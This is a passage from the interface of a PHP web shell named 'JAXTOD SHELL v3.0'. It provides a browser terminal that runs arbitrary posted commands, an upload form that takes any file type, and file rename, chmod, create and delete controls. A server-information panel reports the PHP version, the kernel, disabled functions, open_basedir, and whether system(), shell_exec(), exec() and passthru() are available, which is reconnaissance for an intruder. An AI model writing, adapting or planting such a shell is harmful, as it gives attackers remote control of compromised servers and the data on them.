        <div class="ttitle">JAXTOD TERMINAL — <?=h($cwd)?></div>
        <button class="tclr" onclick="clearTerm()">clear</button>
      </div>
      <div id="tout"><?php
        echo '<span class="info-line">JAXTOD SHELL v3.0 — ' . h(php_uname()) . "\n";
        echo h($whoami) . '@' . h($hostname) . ' — ' . date('Y-m-d H:i:s') . "\n</span>";
        if ($cmd_out !== '') {
            echo '<span class="cmd-line">$ ' . h($_POST['cmd'] ?? '') . "\n</span>";
            echo '<span class="out-line">' . h($cmd_out) . "\n</span>";
        }
      ?></div>
      <form class="tinput" method="post" action="<?=url(['a'=>'cmd','d'=>urlencode($cwd)])?>" id="cf">
        <span class="tprompt"><?=h($whoami)?>@<?=h($hostname)?>:<?=h(basename($cwd))?>$ </span>
        <input type="text" id="ci" name="cmd" autocomplete="off" spellcheck="false"
               placeholder="type command..." value="<?=h($_POST['cmd']??'')?>">
        <button type="submit" class="trun">▶ RUN</button>
      </form>
    </div>
  </div>
</div>

<!-- UPLOAD VIEW -->
<div class="view" id="v-upl">
  <div style="flex:1;overflow-y:auto;padding:14px">
    <div class="panel">
      <div class="ph"><h3>⬆ UPLOAD FILE TO SERVER</h3></div>
      <div class="pb">
        <form method="post" action="<?=url(['a'=>'upload','d'=>urlencode($cwd)])?>"
              enctype="multipart/form-data" id="upform">
          <div style="font-family:var(--mono);font-size:.76rem;color:var(--fg2);margin-bottom:14px">
            📂 Destination: <span style="color:var(--ac)"><?=h($cwd)?></span>
          </div>
          <div class="upzone" id="upzone" onclick="document.getElementById('uf').click()">
            <div class="upzone-icon">☁</div>
            <div class="upzone-label">Click to browse or drag & drop file here</div>
            <div class="upzone-sub">Any file type — size limit: <?=ini_get('upload_max_filesize')?></div>
            <div class="up-name" id="upname"></div>
          </div>
          <input type="file" name="uf" id="uf" style="display:none" required onchange="showName(this)">
          <div class="row">
            <button type="submit" class="btn bp">⬆ Upload File</button>
            <button type="button" class="btn bn" onclick="document.getElementById('uf').click()">Browse</button>
          </div>
          <!-- progress bar (visual only) -->
          <div id="upbar-wrap" style="display:none;margin-top:12px">
            <div style="background:rgba(0,255,200,.08);border:1px solid var(--b2);border-radius:6px;overflow:hidden;height:6px">
              <div id="upbar" style="height:100%;background:linear-gradient(90deg,var(--ac2),var(--ac));width:0%;transition:width .3s"></div>
            </div>
            <div style="font-family:var(--mono);font-size:.72rem;color:var(--fg2);margin-top:6px">Uploading...</div>
          </div>
        </form>
      </div>
    </div>
  </div>
</div>

<!-- INFO VIEW -->
<div class="view" id="v-info">
  <div style="flex:1;overflow-y:auto;padding:14px">
    <div class="panel">
      <div class="ph"><h3>ℹ SERVER INFORMATION</h3></div>
      <?php
      function bage($v){
        return $v ? '<span class="badge badge-on">On</span>' : '<span class="badge badge-off">Off</span>';
      }
      $si=[
        'PHP Version'      => phpversion(),
        'OS / Kernel'      => php_uname(),
        'Hostname'         => $hostname,
        'Server IP'        => $srv_ip,
        'Client IP'        => $cli_ip,
        'Server Software'  => $_SERVER['SERVER_SOFTWARE'] ?? 'n/a',
        'Document Root'    => $_SERVER['DOCUMENT_ROOT'] ?? 'n/a',
        'Script'           => __FILE__,
        'Current User'     => $whoami,
        'Disabled Functions'=> ini_get('disable_functions') ?: '-',
        'Open Basedir'     => ini_get('open_basedir') ?: '-',
        'Upload Max'       => ini_get('upload_max_filesize'),
        'Post Max'         => ini_get('post_max_size'),
        'Memory Limit'     => ini_get('memory_limit'),
        'Max Execution'    => ini_get('max_execution_time') . 's',
        'Allow URL Fopen'  => bage(ini_get('allow_url_fopen')),
        'cURL'             => bage(function_exists('curl_init')),
        'GD'               => bage(function_exists('imagecreate')),
        'MySQLi'           => bage(function_exists('mysqli_connect')),
        'PDO'              => bage(class_exists('PDO')),
        'ZipArchive'       => bage(class_exists('ZipArchive')),
        'system()'         => bage(function_exists('system')),
        'shell_exec()'     => bage(function_exists('shell_exec')),
        'exec()'           => bage(function_exists('exec')),
        'passthru()'       => bage(function_exists('passthru')),
      ];
      ?>
      <table class="itbl">
      <?php foreach($si as $k=>$v):?>
        <tr><td><?=h($k)?></td><td><?=$v?></td></tr>
      <?php endforeach?>
      </table>
    </div>
  </div>
</div>

</div><!-- /main -->

<!-- MODALS -->
<!-- Rename -->
<div class="modal" id="m-rn">
  <div class="mbox">
    <h4>✏ RENAME</h4>
    <form method="post" action="<?=url(['a'=>'rename','d'=>urlencode($cwd)])?>">
      <input type="hidden" name="on" id="rn-o">
      <input type="text" name="nn" id="rn-n" placeholder="new name" required>
      <div class="mrow">
        <button type="button" class="btn br" onclick="closeM('m-rn')">Cancel</button>
        <button type="submit" class="btn bg">Rename</button>
      </div>
    </form>
  </div>
</div>

<!-- Chmod -->
<div class="modal" id="m-ch">
  <div class="mbox">
    <h4>⚙ CHMOD</h4>
    <form method="post" action="<?=url(['a'=>'chmod','d'=>urlencode($cwd)])?>">
      <input type="hidden" name="fn" id="ch-f">
      <div style="font-family:var(--mono);font-size:.75rem;color:var(--fg2);margin-bottom:10px" id="ch-c"></div>
      <input type="text" name="mo" id="ch-m" placeholder="755 or 644" maxlength="4" required>
      <div class="mrow">
        <button type="button" class="btn br" onclick="closeM('m-ch')">Cancel</button>
        <button type="submit" class="btn bg">Apply</button>
      </div>
    </form>
  </div>
</div>

<!-- New File -->
<div class="modal" id="m-nf">
  <div class="mbox">
    <h4>+ NEW FILE</h4>
    <form method="post" action="<?=url(['a'=>'mkfile','d'=>urlencode($cwd)])?>">
      <input type="text" name="fn" placeholder="filename.php" required>
      <div class="mrow">
        <button type="button" class="btn br" onclick="closeM('m-nf')">Cancel</button>
        <button type="submit" class="btn bg">Create</button>
      </div>
    </form>
  </div>
</div>

<!-- New Dir -->
<div class="modal" id="m-nd">
  <div class="mbox">
    <h4>+ NEW DIRECTORY</h4>
    <form method="post" action="<?=url(['a'=>'mkdir','d'=>urlencode($cwd)])?>">
      <input type="text" name="dn" placeholder="dirname" required>
      <div class="mrow">
        <button type="button" class="btn br" onclick="closeM('m-nd')">Cancel</button>
        <button type="submit" class="btn bg">Create</button>
      </div>
    </form>
  </div>
</div>

<!-- Hidden del form -->
<form id="df" method="get" action="<?=url()?>" style="display:none">
  <input type="hidden" name="a" value="del">
  <input type="hidden" name="d" value="<?=h(urlencode($cwd))?>">
  <input type="hidden" name="f" id="df-f">
</form>

<script>
// Tab switch
function sw(name, el) {
  document.querySelectorAll('.view').forEach(v => v.classList.remove('on'));
  document.querySelectorAll('.tab').forEach(t => t.classList.remove('on'));
  document.getElementById('v-' + name).classList.add('on');
  el.classList.add('on');
  if (name === 'term') {
    var ci = document.getElementById('ci');
    if (ci) setTimeout(() => ci.focus(), 80);
  }
}

// Modals
function openM(id) {
  document.getElementById(id).classList.add('on');
  setTimeout(() => {
    var f = document.querySelector('#'+id+' input[type=text]');
    if (f) f.focus();
  }, 60);
}
function closeM(id) { document.getElementById(id).classList.remove('on'); }
document.querySelectorAll('.modal').forEach(m =>
  m.addEventListener('click', e => { if (e.target === m) m.classList.remove('on'); })
);
document.addEventListener('keydown', e => {
  if (e.key === 'Escape') document.querySelectorAll('.modal.on').forEach(m => m.classList.remove('on'));
});

function oRename(nm) {
  document.getElementById('rn-o').value = nm;
  document.getElementById('rn-n').value = nm;
  openM('m-rn');
}
function oChmod(nm, perm) {
  document.getElementById('ch-f').value = nm;
  document.getElementById('ch-c').textContent = 'Current: ' + perm;
  document.getElementById('ch-m').value = '';
  openM('m-ch');
}
function oDel(nm) {
  if (!confirm('Delete: "' + nm + '"?')) return;
  document.getElementById('df-f').value = nm;
  document.getElementById('df').submit();
}

// Terminal
var hist = [], hi = -1;
var ci = document.getElementById('ci');
if (ci) {
  ci.addEventListener('keydown', function(e) {
    if (e.key === 'ArrowUp')   { e.preventDefault(); if (hi < hist.length-1) { hi++; ci.value = hist[hist.length-1-hi]; } }
    if (e.key === 'ArrowDown') { e.preventDefault(); if (hi > 0) { hi--; ci.value = hist[hist.length-1-hi]; } else { hi=-1; ci.value=''; } }
  });
  document.getElementById('cf').addEventListener('submit', function() {
    var v = ci.value.trim();
    if (v) { hist.push(v); hi = -1; }
  });
}
function clearTerm() {
  var t = document.getElementById('tout');
  t.innerHTML = '<span class="info-line">cleared.\n</span>';
}
// Auto-scroll terminal
var tout = document.getElementById('tout');
if (tout) tout.scrollTop = tout.scrollHeight;
// Focus terminal if on that tab
if (document.getElementById('v-term').classList.contains('on') && ci) ci.focus();

// Upload UX
function showName(inp) {
  var n = inp.files[0] ? inp.files[0].name : '';
  document.getElementById('upname').textContent = n ? '📄 ' + n : '';
}
// Drag & drop
var uz = document.getElementById('upzone');
var uf = document.getElementById('uf');
if (uz && uf) {
  uz.addEventListener('dragover', e => { e.preventDefault(); uz.classList.add('drag'); });
  uz.addEventListener('dragleave', () => uz.classList.remove('drag'));
  uz.addEventListener('drop', e => {
    e.preventDefault(); uz.classList.remove('drag');
    if (e.dataTransfer.files.length) {
      uf.files = e.dataTransfer.files;
      showName(uf);
    }
  });
}
// Upload progress (fake for UX — real progress needs XHR)
document.getElementById('upform')?.addEventListener('submit', function() {
  var bar = document.getElementById('upbar');
  var wrap = document.getElementById('upbar-wrap');
  if (bar && wrap) {
    wrap.style.display = 'block';
    var pct = 0;
    var iv = setInterval(() => {
      pct = Math.min(pct + Math.random() * 15, 92);
      bar.style.width = pct + '%';
      if (pct >= 92) clearInterval(iv);
    }, 150);
  }
});

// Auto-dismiss alerts
setTimeout(() => {
  document.querySelectorAll('.alert').forEach(a => {
    a.style.transition = 'opacity .5s';
    a.style.opacity = '0';
    setTimeout(() => a.remove(), 500);
  });
}, 4000);
</script>
</body>
</html>